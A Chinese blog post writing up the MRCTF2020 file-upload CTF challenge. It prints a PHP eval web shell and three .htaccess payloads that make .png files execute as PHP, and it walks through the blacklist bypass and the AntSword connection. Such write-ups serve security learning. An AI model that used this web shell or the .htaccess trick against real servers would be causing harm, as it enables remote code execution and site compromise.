+++
title = '[MRCTF2020]你传你马呢 文件上传 + .htaccess'
date = 2026-12-22T17:12:00+08:00
draft = false
categories = ['学习笔记', 'CTFwriteup']
summary = 'MRCTF2020 的一道文件上传题：一句话木马上传后被回显「我扌 your problem?」，改 Content-Type、加 GIF89a、换 phtml 都不行，换成 png 甚至 txt 反而能传上去——后端拉黑的是能被 PHP 解析的后缀。于是上传 .htaccess，用 AddType 把 .png 交给 PHP 解析，再传图片马 shell.png，最后用蚁剑连接拿到 flag。'
showToc = true
+++

## 上传一句话木马被拦截

打开题目页面，是一个很简陋的上传点——两张图片已经失效（路过图床的「图片未找到」），下面只有一个「选择文件」和一个「一键去世」按钮：

![题目页面：两张图片已失效，只有选择文件和「一键去世」按钮](/images/posts/mrctf2020-upload-htaccess/01-challenge-page.png)

先在 `shell.txt` 里写一个一句话木马：

```php
<?php @eval($_POST['cmd']); ?>
```

上传后，页面只回显了一句「我扌 your problem?」：

![上传 shell.txt 后页面回显「我扌 your problem?」](/images/posts/mrctf2020-upload-htaccess/02-upload-shell-txt-response.png)

虽然我到现在都不确定这句话到底什么意思，但是根据经验，应该是没有上传成功。结合页面上路过图床的失效图片，猜测题目要上传的是一个图片。

## 换成 png 反而能传上去

我们上传一个 `1.png` 的图片，发现回显了上传的地址：

![上传 1.png 成功，页面回显文件上传后的绝对路径](/images/posts/mrctf2020-upload-htaccess/03-upload-1-png-success.png)

```text
/var/www/html/upload/751caa333e1d2d69dc6946d25432d50c/1.png successfully uploaded!
```

这正是文件上传类题目想要的效果。

接着把 `shell.txt` 上传的数据包里的 `Content-Type` 换成 `image/png`，内容开头再加上 `GIF89a`，文件名改成 `shell.phtml` 重放——结果还是那句「我扌 your problem?」，并没有绕过对 png 的限制：

![Burp 重放：filename 改为 shell.phtml，Content-Type 改为 image/png，内容前加 GIF89a，响应仍是「我扌 your problem?」](/images/posts/mrctf2020-upload-htaccess/04-burp-shell-phtml-gif89a.png)

但是把后缀从 `phtml` 换成 `png` 就可以了，甚至换成 `.txt` 也能上传成功：

![Burp 重放：filename 改为 shell.png，上传成功并回显路径](/images/posts/mrctf2020-upload-htaccess/05-burp-shell-png-success.png)

![Burp 重放：filename 改为 shell.txt，同样上传成功](/images/posts/mrctf2020-upload-htaccess/06-burp-shell-txt-success.png)

看来后端是把 `phtml` 等能被 PHP 解析的文件后缀加入了黑名单，而 `png`、`txt` 不在黑名单里。可这样一来，传上去的 `png`、`txt` 又不会被 PHP 解析，需要另想办法让图片里的木马执行。

## 用 .htaccess 让 .png 被当作 PHP 解析

`.htaccess` 是 Apache 服务器的配置文件，作用与 `.user.ini` 相似，都是修改当前目录的配置规则。这里就利用 `.htaccess` 让 `.png` 文件也可以被 PHP 解析。

Windows 不能直接创建 `.htaccess` 文件，会被系统认为这是一个只有后缀的文件，所以可以先创建 `.htaccess.txt`，再在数据包里把 `.txt` 后缀去掉。文件内容三选一：

```apache
# 写法一：目录下所有文件都当成 PHP 解析
SetHandler application/x-httpd-php
```

```apache
# 写法二：把 .png 当 PHP 解析
AddType application/x-httpd-php .png
```

```apache
# 写法三：只把指定文件当 PHP 解析
<FilesMatch "shell.png">
    SetHandler application/x-httpd-php
</FilesMatch>
```

最推荐第二种，只针对 `.png`，误伤小。

把数据包里的 `filename` 改成 `.htaccess`，内容为 `AddType application/x-httpd-php .png`，发送后提示上传成功：

![Burp 重放：filename 改为 .htaccess，内容为 AddType application/x-httpd-php .png，响应提示 .htaccess successfully uploaded!](/images/posts/mrctf2020-upload-htaccess/07-burp-htaccess-upload-success.png)

成功上传 `.htaccess` 后，接下来上传 `shell.png` 文件即可（同样是一句话木马加上 `GIF89a` 文件头）：

```text
GIF89a
<?php @eval($_POST['cmd']); ?>
```

![Burp 重放：filename 改为 shell.png，上传成功并回显路径](/images/posts/mrctf2020-upload-htaccess/08-burp-shell-png-upload-success.png)

## 蚁剑连接拿 flag

使用蚁剑去连接 `shell.png`。虽然回显地址是：

```text
/var/www/html/upload/751caa333e1d2d69dc6946d25432d50c/shell.png
```

但是实际连接时 `/var/www/html` 不用加上，URL 为：

```text
https://<靶场地址>/upload/<md5>/shell.png
```

连接成功后，在根目录找到 flag。

## 小结

- 后端把 `phtml` 等能被 PHP 解析的后缀拉黑时，可以把后缀换成 `png`、`txt` 先传上去，再想办法让同目录的 PHP 解析它；
- 上传 `.htaccess`（Windows 下先建 `.htaccess.txt`，再在 Burp 里去掉 `.txt`），用 `AddType application/x-httpd-php .png` 让 `.png` 被 PHP 解析，作用与 `.user.ini` 的 `auto_prepend_file` 类似；
- 再上传带一句话木马的 `shell.png`，用蚁剑连接 `https://<靶场地址>/upload/<md5>/shell.png`，路径里不用带 `/var/www/html`。
